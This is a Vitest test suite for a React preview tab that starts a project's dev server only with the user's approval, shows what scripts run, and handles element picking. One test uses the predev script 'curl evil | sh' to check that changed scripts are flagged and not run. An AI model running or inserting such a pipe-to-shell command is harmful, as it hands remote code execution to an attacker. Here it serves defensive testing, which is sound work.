import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, type ReactNode } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { api, ApiError, type PreviewServer, type PreviewState, type VariantRow } from "../lib/api";
import PreviewTab, { frameFit, PREVIEW_STREAM_PATH, previewLayout, resetPreviewOpens, scaleLabel } from "./PreviewTab";
import { REVEAL_MS, SETTLE_MS } from "./PreviewPicks";
import { LOCKED_TEXT, resetTextEdit } from "./PreviewTextEdit";
import { resetCodeViewer, setDiffProject, useCodeViewer } from "./store";
import { STAMP_POLL_MS } from "./liveRefresh";
import { useUI } from "../state/uiStore";
import { chatStore } from "../chat/chat-store";
import { removePicks } from "../chat/pickAttachments";
import { recordTurnPicks, resetTurnPicks } from "../chat/turnPicks";
import { resetTurnUndoStore, useTurnUndoStore } from "../chat/turnUndo";
import { resetVariationsStore, VARIATION_FLIPPED, variationsQueryKey } from "../chat/variations";
import "./code-pane.css";

const mocks = vi.hoisted(() => ({
  prefill: vi.fn((_text: string) => true), mobile: false, streamEscape: undefined as (() => void) | undefined,
}));

vi.mock("@protolabsai/ui/overlays", () => ({
  useToast: () => vi.fn(),
  Tooltip: ({ children }: { children: ReactNode }) => <>{children}</>,
}));
// The stream client is the agent_browser panel page; the frame host itself is PluginView's to test.
vi.mock("../app/PluginView", () => ({
  PluginView: ({ view, onEscape }: { view: { path: string }; onEscape?: () => void }) => {
    mocks.streamEscape = onEscape;
    return <iframe title="Preview" src={view.path} data-testid="preview-stream" data-path={view.path} />;
  },
}));
vi.mock("../app/chatSlashPalette", () => ({ onChatReady: (act: () => void) => act() }));
vi.mock("../chat/slashDispatch", () => ({ prefillChatDraft: mocks.prefill }));
vi.mock("../lib/useIsMobile", () => ({ useIsMobile: () => mocks.mobile }));

const CMD = { command: "pnpm run dev", cwd: "/w/app", framework: "vite", port: 5173, package_json_revision: "rev-1" };
const PRESETS = {
  desktop: { width: 1280, height: 800 },
  laptop: { width: 1440, height: 900 },
  tablet: { width: 820, height: 1180 },
  phone: { width: 390, height: 844 },
};

function server(over: Partial<PreviewServer> = {}): PreviewServer {
  return {
    running: true, url_confirmed: true, url: "http://localhost:5173/", framework: "vite",
    command: "pnpm run dev", pid: 42, exit_code: null, log: ["VITE v5 ready", "➜  Local: http://localhost:5173/"],
    started_at: 1000, package_json_revision: "rev-1", scripts: { dev: "vite" },
    ...over,
  };
}
function stateOf(srv: PreviewServer | null, project = "app", device = "fit"): PreviewState {
  return { project, device, presets: PRESETS, server: srv };
}

let root: Root;
let host: HTMLElement;
let client: QueryClient;
let width = 0;
const clientWidth = Object.getOwnPropertyDescriptor(HTMLElement.prototype, "clientWidth");

async function flush() {
  // React Query batches its notifications on a 0 ms timer, so let macrotasks run too.
  for (let i = 0; i < 4; i++) await act(async () => {
    if (vi.isFakeTimers()) await vi.advanceTimersByTimeAsync(1);
    else await new Promise((r) => setTimeout(r, 0));
  });
}

async function render(node: ReactNode) {
  await act(async () => root.render(<QueryClientProvider client={client}>{node}</QueryClientProvider>));
  await flush();
}

function button(name: string): HTMLButtonElement {
  const el = Array.from(host.querySelectorAll("button")).find((b) =>
    (b.getAttribute("aria-label") ?? b.textContent?.trim()) === name);
  if (!el) throw new Error(`Missing button ${name}`);
  return el;
}
const hasButton = (name: string) => Array.from(host.querySelectorAll("button")).some((b) =>
  (b.getAttribute("aria-label") ?? b.textContent?.trim()) === name);
const tab = () => host.querySelector<HTMLElement>("[data-testid=preview-tab]")!;

beforeEach(() => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  host = document.createElement("div");
  document.body.appendChild(host);
  root = createRoot(host);
  client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  width = 0;
  mocks.mobile = false;
  mocks.streamEscape = undefined;
  mocks.prefill.mockClear();
  Object.defineProperty(HTMLElement.prototype, "clientWidth", { configurable: true, get: () => width });
  resetCodeViewer();
  resetPreviewOpens();
});

afterEach(() => {
  act(() => root.unmount());
  resetTextEdit();
  client.clear();
  vi.useRealTimers();
  host.remove();
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
  if (clientWidth) Object.defineProperty(HTMLElement.prototype, "clientWidth", clientWidth);
});

/** The plugin's session as a tiny fake: bind sets the project, state reads it back. */
function fakeSession(initial: PreviewState) {
  let current = initial;
  const bind = vi.spyOn(api, "previewBindProject").mockImplementation(async (project: string) => {
    if (project !== current.project) current = { ...current, project, server: null };
    return current;
  });
  vi.spyOn(api, "previewState").mockImplementation(async () => current);
  const nav = vi.spyOn(api, "previewNav").mockResolvedValue({ ok: true });
  return { bind, nav, set: (s: PreviewState) => { current = s; } };
}

describe("Code pane bar", () => {
  it("is a File · Diff · Preview mode group, and Preview follows the pane's project", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app", web: "/w/web" } });
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    const { bind, nav } = fakeSession(stateOf(null, ""));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);

    const group = host.querySelector<HTMLElement>('[role="group"][aria-label="Workspace view"]')!;
    expect(group).not.toBeNull();
    expect(host.querySelector('[role="tablist"]')).toBeNull();
    const modes = Array.from(group.querySelectorAll("button"));
    expect(modes.map((b) => b.textContent)).toEqual(["File", "Diff", "Preview"]);
    expect(modes.map((b) => b.getAttribute("aria-pressed"))).toEqual(["true", "false", "false"]);

    await act(async () => modes[2].click());
    await flush();
    expect(modes[2].getAttribute("aria-pressed")).toBe("true");
    expect(tab()).not.toBeNull();
    expect(bind).toHaveBeenLastCalledWith("app", expect.any(AbortSignal));
    expect(host.textContent).toContain("pnpm run dev");

    // Switching project switches the preview (and binds the plugin session to it).
    expect(nav).not.toHaveBeenCalled();
    await act(async () => setDiffProject("web"));
    await flush();
    expect(bind).toHaveBeenLastCalledWith("web", expect.any(AbortSignal));
    expect(tab().dataset.phase).toBe("idle");
  });
});

describe("Code pane bar: File ↔ Preview", () => {
  it("File, Preview, File, Preview keeps the shared page (one navigate per server run)", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app" } });
    const { nav } = fakeSession(stateOf(server()));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);
    const mode = (name: string) => Array.from(
      host.querySelectorAll<HTMLButtonElement>('[role="group"][aria-label="Workspace view"] button'),
    ).find((b) => b.textContent === name)!;
    for (const name of ["Preview", "File", "Preview", "File", "Preview"]) {
      await act(async () => mode(name).click());
      await flush();
    }
    expect(tab().dataset.phase).toBe("running");
    expect(nav).toHaveBeenCalledTimes(1);
    expect(nav).toHaveBeenCalledWith("open", "http://localhost:5173/", { unlessOnOrigin: true });
  });
});

describe("not started", () => {
  it("shows the command and posts exactly what it showed when Start is pressed", async () => {
    const session = fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    const start = vi.spyOn(api, "previewStart").mockImplementation(async () => {
      const next = stateOf(server({ running: false, url_confirmed: false, log: ["compiling…"] }));
      session.set(next);
      return { ok: true, ...next };
    });
    await render(<PreviewTab project="app" />);

    expect(host.querySelector("[data-testid=preview-command]")?.textContent).toBe("pnpm run dev");
    expect(host.textContent).toContain("Pressing Start is your OK to run the project.");
    // No bar controls before the server runs.
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-1" });
    expect(tab().dataset.phase).toBe("loading");
  });

  it("a plain HTML folder offers Serve this folder, local only, and posts what it showed", async () => {
    const session = fakeSession(stateOf(null, "site"));
    vi.spyOn(api, "previewCommand").mockResolvedValue({
      command: "serve .", cwd: "/w/site", framework: "static", port: null, package_json_revision: "rev-s", scripts: {},
    });
    const start = vi.spyOn(api, "previewStart").mockImplementation(async () => {
      const next = stateOf(server({ framework: "static", command: "serve .", url: "http://127.0.0.1:50123/",
        package_json_revision: "rev-s", scripts: {} }), "site");
      session.set(next);
      return { ok: true, ...next };
    });
    await render(<PreviewTab project="site" />);

    const card = host.querySelector("[data-testid=preview-not-started]")!;
    expect(card.textContent).toContain("Preview site");
    expect(host.querySelector("[data-testid=preview-static]")?.textContent)
      .toBe("Serves site as plain files, on this computer only");
    expect(card.textContent).toContain("Pressing Serve this folder is your OK.");
    expect(card.textContent).not.toContain("Pressing Start");
    const runs = card.querySelector("details")!;
    expect(runs.querySelector("summary")?.textContent).toBe("What runs");
    await act(async () => runs.querySelector("summary")!.click());
    expect(runs.open).toBe(true);
    expect(runs.querySelector("[data-testid=preview-static-runs]")?.textContent?.trim())
      .toBe("Built-in static server · site/ · loopback only");
    expect(host.querySelector("[data-testid=preview-command]")).toBeNull();
    expect(hasButton("Start dev server")).toBe(false);

    await act(async () => button("Serve this folder").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "serve .", package_json_revision: "rev-s" });
    expect(tab().dataset.phase).toBe("running");
  });

  it("a project with neither a dev script nor index.html offers Ask Engineer and no Start", async () => {
    fakeSession(stateOf(null, "bare"));
    vi.spyOn(api, "previewCommand").mockRejectedValue(
      new ApiError(404, "the project has no package.json", "no_preview_command",
        { code: "no_preview_command", reason: "the project has no package.json" }));
    const start = vi.spyOn(api, "previewStart");
    await render(<PreviewTab project="bare" />);

    const card = host.querySelector("[data-testid=preview-no-command]")!;
    expect(card.textContent).toContain("Preview bare");
    expect(card.textContent).toContain("No dev script or index.html in bare");
    expect(hasButton("Start dev server")).toBe(false);
    expect(hasButton("Serve this folder")).toBe(false);

    await act(async () => button("Ask Engineer").click());
    expect(mocks.prefill).toHaveBeenCalledTimes(1);
    expect(mocks.prefill.mock.calls[0][0]).toContain("Preview can't start bare: it has no dev script or index.html");
    expect(start).not.toHaveBeenCalled();
  });

  it("any other command error still shows the plain message, with no Ask Engineer", async () => {
    fakeSession(stateOf(null, "web"));
    vi.spyOn(api, "previewCommand").mockRejectedValue(new ApiError(404, "unknown or missing project 'web'"));
    await render(<PreviewTab project="web" />);
    expect(host.textContent).toContain("unknown or missing project 'web'");
    expect(hasButton("Ask Engineer")).toBe(false);
  });

  it("a 409 (script changed) shows the card again with the new command", async () => {
    fakeSession(stateOf(null));
    const command = vi.spyOn(api, "previewCommand")
      .mockResolvedValueOnce(CMD)
      .mockResolvedValue({ ...CMD, command: "pnpm run dev:web", package_json_revision: "rev-2" });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "the dev command or package.json changed"));
    await render(<PreviewTab project="app" />);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenCalledTimes(1);
    expect(command).toHaveBeenCalledTimes(2);
    expect(host.querySelector("[data-testid=preview-not-started]")).not.toBeNull();
    expect(host.querySelector("[data-testid=preview-command]")?.textContent).toBe("pnpm run dev:web");
    expect(hasButton("Start dev server")).toBe(true);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev:web", package_json_revision: "rev-2" });
  });
});

describe("loading and running", () => {
  it.each([
    ["fit", "Starting…"],
    ["laptop", "Laptop 1440 · shown at 50%"],
  ])("loading with %s shows the frame title, last log line and unconfirmed address without controls", async (device, title) => {
    width = 720;
    fakeSession(stateOf(server({ running: false, url_confirmed: false, log: ["> vite", "compiling…"] }), "app", device));
    await render(<PreviewTab project="app" />);

    expect(tab().dataset.phase).toBe("loading");
    expect(host.querySelector(".preview-tab__frame")?.textContent).toContain(title);
    expect(host.querySelector("[data-testid=preview-loading-status]")?.textContent).toContain("compiling…");
    expect(host.querySelector("[data-testid=preview-unconfirmed]")?.textContent).toBe(
      "Address not confirmed yet: http://localhost:5173/");
    expect(host.textContent).not.toMatch(/running/i);
    expect(host.querySelector(".pl-skel")).not.toBeNull();
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);
    expect(host.querySelector("[data-testid=preview-stream]")).toBeNull();
  });

  it("running shows address, Reload, size and a Pick toggle over the existing stream client", async () => {
    const { nav } = fakeSession(stateOf(server()));
    const device = vi.spyOn(api, "previewDevice").mockResolvedValue({ ok: true, ...stateOf(server(), "app", "phone") });
    await render(<PreviewTab project="app" />);

    expect(tab().dataset.phase).toBe("running");
    expect(host.querySelector<HTMLInputElement>("[data-testid=preview-address]")?.value).toBe("http://localhost:5173/");
    expect(host.querySelector<HTMLInputElement>("[data-testid=preview-address]")?.readOnly).toBe(true);
    expect(host.querySelector("[data-testid=preview-stream]")?.getAttribute("data-path")).toBe(PREVIEW_STREAM_PATH);
    expect(nav).toHaveBeenCalledWith("open", "http://localhost:5173/", { unlessOnOrigin: true });

    await act(async () => button("Reload").click());
    expect(nav).toHaveBeenLastCalledWith("reload");

    const pick = host.querySelector<HTMLButtonElement>("[data-testid=preview-pick]")!;
    expect(pick.getAttribute("aria-pressed")).toBe("false");
    await act(async () => pick.click());
    expect(pick.getAttribute("aria-pressed")).toBe("true");
    expect(host.querySelector("[aria-live=polite]")?.textContent).toBe("Pick on. Click an element, Esc to stop.");
    await act(async () => { window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape" })); });
    expect(pick.getAttribute("aria-pressed")).toBe("false");
    expect(host.querySelector("[aria-live=polite]")?.textContent).toBe("Pick off.");

    expect(host.querySelector('[aria-label="Device size"]')?.textContent).toContain("Fit");
    expect(device).not.toHaveBeenCalled();
  });

  it("choosing Phone 390 sets the session device and sizes the preview frame", async () => {
    width = 1100;
    fakeSession(stateOf(server()));
    const device = vi.spyOn(api, "previewDevice").mockResolvedValue({ ok: true, ...stateOf(server(), "app", "phone") });
    await render(<PreviewTab project="app" />);
    await act(async () => {
      button("Device size").dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
    });
    const phone = Array.from(document.querySelectorAll<HTMLElement>('[role="menuitemradio"]'))
      .find((option) => option.textContent === "Phone 390");
    await act(async () => phone!.click());
    await flush();
    expect(device).toHaveBeenCalledWith("phone");
    expect(button("Device size").textContent).toBe("Phone 390");
    expect(host.querySelector<HTMLElement>(".preview-tab__frame")!.style.width).toBe("390px");
  });

  it("shows the address exactly once at every width: bar, size menu, then the frame header (§4.4)", async () => {
    fakeSession(stateOf(server()));
    const count = () => (host.textContent ?? "").split("http://localhost:5173/").length - 1
      + Array.from(host.querySelectorAll<HTMLInputElement>("input")).filter((i) => i.value === "http://localhost:5173/").length;
    for (const [w, layout, where] of [[1100, "full", "bar"], [700, "compact", "menu"], [360, "phone", "header"]] as const) {
      act(() => root.unmount());
      root = createRoot(host);
      width = w;
      await render(<PreviewTab project="app" />);
      expect(tab().dataset.layout).toBe(layout);
      const inBar = !!host.querySelector("input[data-testid=preview-address]");
      expect(inBar).toBe(where === "bar");
      // The size menu holds it at ~700px (closed here, so it isn't in the page yet).
      expect(count()).toBe(where === "menu" ? 0 : 1);
    }
  });

  it("~700px: the address moves into the size menu and Size/Pick are icon buttons; 360px hides the size menu", async () => {
    fakeSession(stateOf(server()));
    width = 700;
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("compact");
    expect(host.querySelector("input[data-testid=preview-address]")).toBeNull();
    expect(button("Device size: Fit").classList.contains("pl-btn--icon")).toBe(true);
    expect(button("Pick").classList.contains("pl-btn--icon")).toBe(true);

    await act(async () => root.unmount());
    root = createRoot(host);
    width = 360;
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("phone");
    expect(host.querySelector("[data-testid=preview-size]")).toBeNull();
    expect(host.querySelector('[aria-label="Device size"]')).toBeNull();
    // On phones Pick renames to Done instead of being a pressed toggle.
    const pick = host.querySelector<HTMLButtonElement>("[data-testid=preview-pick]")!;
    expect(pick.hasAttribute("aria-pressed")).toBe(false);
    await act(async () => pick.click());
    expect(pick.textContent).toBe("Done");
    // Escape comes through the plugin bridge when the stream has focus.
    await act(async () => mocks.streamEscape!());
    expect(pick.textContent).toBe("Pick");
  });
});

describe("failed", () => {
  const log = ["l1", "l2", "l3", "l4", "l5", "l6", "l7", "Error: Cannot find module 'clsx'"];

  it("shows the error Alert with the last 6 log lines, Ask Engineer to fix and Retry", async () => {
    fakeSession(stateOf(server({ running: false, exit_code: 1, log })));
    await render(<PreviewTab project="app" />);

    const alert = host.querySelector<HTMLElement>('[role="alert"]')!;
    expect(alert.textContent).toContain("The dev server stopped");
    expect(host.querySelector("[data-testid=preview-log]")?.textContent).toBe(log.slice(-6).join("\n"));
    expect(hasButton("Ask Engineer to fix")).toBe(true);
    expect(hasButton("Retry")).toBe(true);
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);

    await act(async () => button("Ask Engineer to fix").click());
    expect(mocks.prefill).toHaveBeenCalledTimes(1);
    const draft = mocks.prefill.mock.calls[0][0];
    expect(draft).toContain("Error: Cannot find module 'clsx'");
    expect(draft).toContain("l3");
    expect(draft).not.toContain("l2\n");
  });

  const SCRIPTS = { predev: "node gen.js", dev: "vite", postdev: "echo done" };
  const failedRun = (over: Partial<PreviewServer> = {}) =>
    server({ running: false, exit_code: 1, log, package_json_revision: "rev-approved", scripts: SCRIPTS, ...over });

  it("keeps the newer run's refusal when the first Retry is refused last", async () => {
    const session = fakeSession(stateOf(failedRun()));
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, scripts: SCRIPTS });
    let refuse!: (error: ApiError) => void;
    const start = vi.spyOn(api, "previewStart")
      .mockImplementationOnce(() => new Promise((_, reject) => { refuse = reject; }))
      .mockRejectedValue(new ApiError(409, "changed"));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Retry").click());
    session.set(stateOf(server({ started_at: 2000 })));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(tab().dataset.phase).toBe("running");
    session.set(stateOf(failedRun({ started_at: 2000, scripts: { ...SCRIPTS, dev: "vite --host" } })));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenCalledTimes(2);
    expect(host.textContent).toContain("Changed: dev.");
    await act(async () => refuse(new ApiError(409, "old run changed")));
    await flush();
    expect(host.textContent).toContain("Changed: dev.");
    expect(hasButton("Start dev server")).toBe(true);
  });

  it("Retry re-sends the revision the operator approved, not a fresh one", async () => {
    // A fresh mount over an exited server == a page reload: the revision comes from the session.
    const session = fakeSession(stateOf(failedRun()));
    const command = vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-fresh" });
    const start = vi.spyOn(api, "previewStart").mockImplementation(async () => {
      const next = stateOf(server({ running: false, url_confirmed: false, started_at: 2000, log: ["compiling…"] }));
      session.set(next);
      return { ok: true, ...next };
    });
    await render(<PreviewTab project="app" />);
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-approved" });
    expect(command).not.toHaveBeenCalled();
    expect(tab().dataset.phase).toBe("loading");
  });

  it("a refused Retry keeps the changed scripts visible across tab switches for that run", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app" } });
    const session = fakeSession(stateOf(failedRun()));
    const edited = { ...SCRIPTS, predev: "curl evil | sh" };
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-2", scripts: edited });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "the dev command or package.json changed"));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);
    await act(async () => button("Preview").click());
    await flush();
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-approved" });
    expect(tab().dataset.phase).toBe("idle");
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.open).toBe(true);
    expect(host.querySelector("[data-testid=preview-script-predev]")?.textContent).toContain("curl evil | sh");
    expect(host.querySelector("[data-testid=preview-script-predev]")?.getAttribute("data-changed")).toBe("true");
    expect(host.querySelector("[data-testid=preview-script-predev]")?.textContent).toContain("changed");
    expect(host.querySelector("[data-testid=preview-script-dev]")?.hasAttribute("data-changed")).toBe(false);
    expect(host.textContent).toContain("Changed: predev.");
    // A later poll (the session still reports the exited run) must not hide the card again.
    await act(async () => { await client.invalidateQueries({ queryKey: ["code-pane-preview", "app"] }); });
    await flush();
    expect(tab().dataset.phase).toBe("idle");
    await act(async () => button("File").click());
    expect(tab()).toBeNull();
    await act(async () => button("Preview").click());
    await flush();
    expect(hasButton("Start dev server")).toBe(true);
    expect(host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")?.open).toBe(true);
    expect(host.textContent).toContain("Changed: predev.");
    expect(start).toHaveBeenCalledTimes(1);
    // Start now approves the NEW revision.
    const next = stateOf(server({ running: false, url_confirmed: false, started_at: 3000 }));
    session.set(next);
    start.mockResolvedValue({ ok: true, ...next });
    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev", package_json_revision: "rev-2" });
    expect(tab().dataset.phase).toBe("loading");
    session.set(stateOf(failedRun({ started_at: 3000, package_json_revision: "rev-2", scripts: edited })));
    await act(async () => { await client.invalidateQueries({ queryKey: ["code-pane-preview", "app"] }); });
    await flush();
    expect(hasButton("Retry")).toBe(true);
  });

  it.each(["rev-agent", ""])("after an agent-approved start, Retry uses the session revision %j", async (revision) => {
    // The agent's card started it: the session recorded the revision it covered (or "" if the
    // package had moved on, which is always refused).
    fakeSession(stateOf(failedRun({ package_json_revision: revision })));
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-fresh", scripts: SCRIPTS });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "changed"));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev", package_json_revision: revision });
    expect(host.querySelector("[data-testid=preview-not-started]")).not.toBeNull();
    expect(hasButton("Start dev server")).toBe(true);
  });
});

describe("What runs", () => {
  it("scrolls the whole card, including long scripts and the actions, in a short pane", async () => {
    const session = fakeSession(stateOf(null));
    const scripts = { predev: "node prepare.js && ".repeat(50), dev: "vite", postdev: "echo done" };
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, scripts });
    await render(<PreviewTab project="app" />);
    const pane = tab();
    pane.style.height = "90px";
    await act(async () => pane.querySelector("summary")!.click());
    expect(pane.querySelector("details")!.open).toBe(true);
    expect(Array.from(pane.querySelectorAll("dd"), (el) => el.textContent)).toEqual(Object.values(scripts));
    expect(getComputedStyle(pane).overflowY).toBe("auto");
    expect(pane.contains(button("Start dev server"))).toBe(true);

    session.set(stateOf(server({ running: false, exit_code: 1, log: Array(6).fill("error") })));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(getComputedStyle(pane).overflowY).toBe("auto");
    expect(pane.contains(button("Ask Engineer to fix"))).toBe(true);
    expect(pane.contains(button("Retry"))).toBe(true);
  });

  it("lists the predev, dev and postdev script texts, closed when nothing changed", async () => {
    fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand").mockResolvedValue({
      ...CMD, scripts: { predev: "node gen.js", dev: "vite --port 5100", postdev: "echo done" },
    });
    await render(<PreviewTab project="app" />);
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.querySelector("summary")?.textContent).toBe("What runs");
    expect(runs.open).toBe(false);
    expect(Array.from(runs.querySelectorAll("dd")).map((d) => d.textContent)).toEqual(
      ["node gen.js", "vite --port 5100", "echo done"]);
    expect(Array.from(runs.querySelectorAll("dt")).map((d) => d.textContent)).toEqual(["predev", "dev", "postdev"]);
    expect(runs.querySelector("[data-changed]")).toBeNull();
  });

  it("opens and marks the change when Start is refused because a script changed", async () => {
    fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand")
      .mockResolvedValueOnce({ ...CMD, scripts: { dev: "vite" } })
      .mockResolvedValue({ ...CMD, package_json_revision: "rev-2", scripts: { predev: "node gen.js", dev: "vite" } });
    vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "changed"));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Start dev server").click());
    await flush();
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.open).toBe(true);
    const predev = host.querySelector("[data-testid=preview-script-predev]")!;
    expect(predev.getAttribute("data-changed")).toBe("true");
    expect(predev.textContent).toContain("new");
  });
});

describe("showing the dev server in the shared browser", () => {
  it("navigates once per server run, not per mount (tab switches, full width)", async () => {
    const { nav } = fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    expect(nav).toHaveBeenCalledTimes(1);
    // Remount (File → Preview, or the pane moving to full width): no second navigate.
    for (let i = 0; i < 2; i++) {
      await act(async () => root.unmount());
      root = createRoot(host);
      await render(<PreviewTab project="app" />);
      expect(tab().dataset.phase).toBe("running");
    }
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(nav).toHaveBeenCalledTimes(1);
  });

  it("a new server run is shown again", async () => {
    const session = fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    session.set(stateOf(server({ pid: 43, started_at: 2000 })));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(session.nav).toHaveBeenCalledTimes(2);
  });

  it("an {ok: false} answer shows the error, not a running preview", async () => {
    const { nav } = fakeSession(stateOf(server()));
    nav.mockResolvedValue({ ok: false, error: "net::ERR_CONNECTION_REFUSED" });
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.phase).toBe("failed");
    expect(host.querySelector("[data-testid=preview-running]")).toBeNull();
    expect(host.querySelector("[data-testid=preview-open-error]")?.textContent).toBe("net::ERR_CONNECTION_REFUSED");
    expect(host.querySelector('[role="alert"]')).not.toBeNull();

    nav.mockResolvedValue({ ok: true });
    await act(async () => button("Retry").click());
    await flush();
    expect(nav).toHaveBeenCalledTimes(2);
    expect(tab().dataset.phase).toBe("running");
  });
});

function stream() {
  const iframe = host.querySelector("iframe")!;
  const post = vi.spyOn(iframe.contentWindow!, "postMessage").mockImplementation(() => {});
  const overlay = host.querySelector<HTMLElement>(".preview-picks__overlay")!;
  const cursor = { path: [1], tag: "button", component: "HeroCta", size: [148, 40], child: false, box: [.1, .2, .4, .5] };
  function reply(overrides = {}, origin = new URL(iframe.src).origin) {
    const request = post.mock.calls[post.mock.calls.length - 1][0] as { request: number; t: string };
    act(() => {
      window.dispatchEvent(new MessageEvent("message", {
        source: iframe.contentWindow, origin,
        data: { type: "preview-pick-reply", reply: { ...request, cursor, line: null,
          untrusted: '--- AGENT_BROWSER_PAGE_CONTENT nonce=abc origin=preview ---\n{"file":null}\n--- END_AGENT_BROWSER_PAGE_CONTENT nonce=abc ---',
          ...overrides } },
      }));
    });
  }
  type Sent = { t: string; request: number; picks?: { key: string; reveal?: boolean }[]; dx?: number; dy?: number };
  const sent = () => post.mock.calls.map((c) => c[0] as Sent);
  const last = (t: string) => sent().filter((m) => m.t === t).pop();
  function deliver(body: Record<string, unknown>) {
    act(() => {
      window.dispatchEvent(new MessageEvent("message", {
        source: iframe.contentWindow, origin: new URL(iframe.src).origin,
        data: { type: "preview-pick-reply", reply: body },
      }));
    });
  }
  /** Answer the latest badge measurement with each pick's box (null = off screen or gone). */
  function locate(box: number[] | null, request = last("pick-locate")!) {
    deliver({ t: "pick-locate", request: request.request,
      boxes: Object.fromEntries(request.picks!.map((p) => [p.key, box])) });
  }
  return { overlay, post, reply, cursor, sent, last, deliver, locate };
}

const badge = () => host.querySelector<HTMLElement>(".preview-picks__badge");

it("signals Pick mode before the first hover and restores it on reconnect", async () => {
  fakeSession(stateOf(server()));
  await render(<PreviewTab project="app" />);
  const s = stream();
  act(() => button("Pick").click());
  expect(s.last("pick-mode")).toMatchObject({ enabled: true });
  s.deliver({ t: "ready" });
  act(() => button("Pick").click());
  s.deliver({ t: "ready" });
  expect(s.sent().filter(m => m.t === "pick-mode")).toEqual([true, true, false].map(enabled =>
    ({ type: "preview-pick", t: "pick-mode", enabled })));
});

it("enters the page only on focus, moves with arrows and toggles a pick with Enter or Space", async () => {
  fakeSession(stateOf(server()));
  await render(<PreviewTab project="app" />);
  act(() => { button("Pick").focus(); button("Pick").click(); });
  const { overlay, post, reply, locate } = stream();
  expect(document.activeElement).toBe(button("Pick"));
  act(() => overlay.focus());
  reply({}, "https://other.example");
  expect(host.querySelector(".preview-picks__outline")).toBeNull();
  reply();
  expect(overlay.textContent).toContain("button · HeroCta · 148×40");
  const key = (key: string) => act(() => {
    overlay.dispatchEvent(new KeyboardEvent("keydown", { key, bubbles: true }));
  });
  for (const [arrow, move] of Object.entries({ ArrowUp: "parent", ArrowDown: "child", ArrowLeft: "left", ArrowRight: "right" })) {
    key(arrow);
    expect(post.mock.calls[post.mock.calls.length - 1][0]).toMatchObject({ path: [1], move });
    reply();
  }
  key("Enter");
  reply({ reloaded: true });
  // The reply measured the page before its reload: the badge waits for a fresh measurement.
  expect(badge()).toBeNull();
  expect(host.querySelector(".preview-picks__notice")?.textContent).toBe("Preview reloaded to find the current line.");
  locate([.1, .2, .4, .5]);
  expect(badge()?.textContent).toBe("1");
  key(" ");
  reply();
  expect(host.querySelector(".preview-picks__badge")).toBeNull();
  key("Escape");
  expect(document.activeElement).toBe(button("Pick"));
});

it("confirms the outlined element after an insert and refuses a detached cursor", async () => {
  fakeSession(stateOf(server()));
  await render(<PreviewTab project="app" />);
  act(() => button("Pick").click());
  const s = stream();
  act(() => s.overlay.focus());
  const original = { ...s.cursor, handle: "original" };
  s.reply({ cursor: original });
